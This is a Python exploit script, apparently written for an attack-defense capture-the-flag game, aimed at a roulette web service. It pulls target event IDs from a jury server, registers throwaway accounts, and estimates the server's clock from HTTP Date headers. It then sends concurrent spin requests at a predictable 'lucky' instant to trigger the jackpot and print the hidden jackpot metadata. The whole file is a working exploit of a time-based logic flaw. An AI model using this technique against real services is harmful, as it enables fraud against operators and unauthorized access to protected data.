import json
import secrets
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from email.utils import parsedate_to_datetime
from typing import Any, Optional
from urllib.parse import urlparse

import requests
from bs4 import BeautifulSoup

JURY_IP = "10.10.10.10"
IP = sys.argv[1]
BASE_APP = f"http://{IP}:10000"
ATTACK_DATA_KEY = "pickme-full-house"
REQUEST_TIMEOUT = 15

MAX_ATTEMPTS = 5
LUCKY_PERIOD = 60
LUCKY_SECOND = 17
TARGET_MILLISECOND = 0.275
MIN_LEAD_SECONDS = 1.5
CALIBRATION_POLL_SECONDS = 0.02
CALIBRATION_TIMEOUT = 3.0
COARSE_SLEEP_MARGIN = 0.02
FINE_SLEEP_THRESHOLD = 0.05
TINY_SLEEP_THRESHOLD = 0.002
TINY_SLEEP_SECONDS = 0.001


def fetch_targets() -> list[dict[str, Any]]:
    response = requests.get(
        f"http://{JURY_IP}/api/client/attack_data",
        timeout=REQUEST_TIMEOUT,
    )
    response.raise_for_status()
    payload = response.json()
    raw_items = payload.get(ATTACK_DATA_KEY, {}).get(IP, [])
    targets: list[dict[str, Any]] = []
    for raw_item in raw_items:
        if isinstance(raw_item, str):
            item = json.loads(raw_item.replace("'", '"'))
        else:
            item = raw_item
        if item.get("event_id"):
            targets.append(item)
    return targets


def _dated_request(session: requests.Session) -> tuple[Optional[float], float]:
    start = time.time()
    response = session.get(f"{BASE_APP}/login", timeout=REQUEST_TIMEOUT)
    end = time.time()
    midpoint = (start + end) / 2
    date_header = response.headers.get("Date")
    if not date_header:
        return None, midpoint
    try:
        date_value = parsedate_to_datetime(date_header).timestamp()
    except (TypeError, ValueError):
        return None, midpoint
    return date_value, midpoint


def calibrate_clock_offset(session: requests.Session) -> float:
    try:
        previous_date, previous_midpoint = _dated_request(session)
    except requests.RequestException:
        return 0.0
    if previous_date is None:
        return 0.0
    deadline = time.time() + CALIBRATION_TIMEOUT
    while time.time() < deadline:
        time.sleep(CALIBRATION_POLL_SECONDS)
        try:
            current_date, current_midpoint = _dated_request(session)
        except requests.RequestException:
            continue
        if current_date is None:
            continue
        if current_date == previous_date + 1:
            boundary_local = (previous_midpoint + current_midpoint) / 2
            return current_date - boundary_local
        previous_date, previous_midpoint = current_date, current_midpoint
    return previous_date + 0.5 - previous_midpoint


def next_lucky_target(offset: float) -> float:
    server_now = time.time() + offset
    minute_start = int(server_now) // LUCKY_PERIOD * LUCKY_PERIOD
    target_server = minute_start + LUCKY_SECOND + TARGET_MILLISECOND
    if target_server < server_now + MIN_LEAD_SECONDS:
        target_server += LUCKY_PERIOD
    return target_server - offset


def sleep_until(target: float) -> None:
    while True:
        remaining = target - time.time()
        if remaining <= 0:
            return
        if remaining > FINE_SLEEP_THRESHOLD:
            time.sleep(remaining - COARSE_SLEEP_MARGIN)
        elif remaining > TINY_SLEEP_THRESHOLD:
            time.sleep(TINY_SLEEP_SECONDS)


def register_and_login(session: requests.Session) -> bool:
    username = "spin_" + secrets.token_hex(6)
    password = secrets.token_hex(12)
    try:
        registration = session.post(
            f"{BASE_APP}/register",
            data={"user": username, "pwd": password, "pwd2": password},
            allow_redirects=False,
            timeout=REQUEST_TIMEOUT,
        )
    except requests.RequestException:
        return False
    if registration.status_code != 302:
        return False
    if "login" not in registration.headers.get("Location", ""):
        return False
    try:
        authentication = session.post(
            f"{BASE_APP}/login",
            data={"user": username, "pwd": password},
            allow_redirects=False,
            timeout=REQUEST_TIMEOUT,
        )
    except requests.RequestException:
        return False
    if authentication.status_code != 302:
        return False
    return urlparse(authentication.headers.get("Location", "")).path == "/"


def spin_for_meta(session: requests.Session, event_id: str) -> Optional[str]:
    try:
        response = session.post(
            f"{BASE_APP}/roulette/spin",
            data={"event_id": event_id},
            timeout=REQUEST_TIMEOUT,
        )
    except requests.RequestException:
        return None
    if response.status_code != 200:
        return None
    page = BeautifulSoup(response.text, "html.parser")
    element = page.find("pre", id="jackpot-meta")
    if element is None:
        return None
    return element.get_text(strip=True)


def prepare_session() -> Optional[requests.Session]:
    session = requests.Session()
    if not register_and_login(session):
        return None
    return session


def spin_batch(
    batch: list[tuple[str, requests.Session]],
) -> list[tuple[str, Optional[str]]]:
    if len(batch) == 1:
        event_id, session = batch[0]
        return [(event_id, spin_for_meta(session, event_id))]
    with ThreadPoolExecutor(max_workers=len(batch)) as executor:
        futures = [
            (event_id, executor.submit(spin_for_meta, session, event_id))
            for event_id, session in batch
        ]
        return [(event_id, future.result()) for event_id, future in futures]


def main() -> None:
    try:
        targets = fetch_targets()
    except (requests.RequestException, ValueError, KeyError) as exc:
        print(f"не удалось получить attack_data: {exc}", file=sys.stderr)
        return
    if not targets:
        print("в attack_data нет целей", file=sys.stderr)
        return

    offset = calibrate_clock_offset(requests.Session())
    pending = [str(item["event_id"]) for item in targets]
    attempts_left = MAX_ATTEMPTS
    while pending and attempts_left > 0:
        attempt = MAX_ATTEMPTS - attempts_left + 1
        batch: list[tuple[str, requests.Session]] = []
        for event_id in pending:
            session = prepare_session()
            if session is None:
                print(
                    f"{event_id}: не удалось войти, попытка {attempt}",
                    file=sys.stderr,
                )
                continue
            batch.append((event_id, session))
        if not batch:
            attempts_left -= 1
            continue
        target = next_lucky_target(offset)
        sleep_until(target)
        solved: set[str] = set()
        for event_id, meta in spin_batch(batch):
            if meta is not None:
                print(meta)
                solved.add(event_id)
            else:
                print(f"{event_id}: промах, попытка {attempt}", file=sys.stderr)
        pending = [event_id for event_id in pending if event_id not in solved]
        if not solved:
            attempts_left -= 1

    for event_id in pending:
        print(f"{event_id}: не удалось сорвать джекпот", file=sys.stderr)


if __name__ == "__main__":
    main()
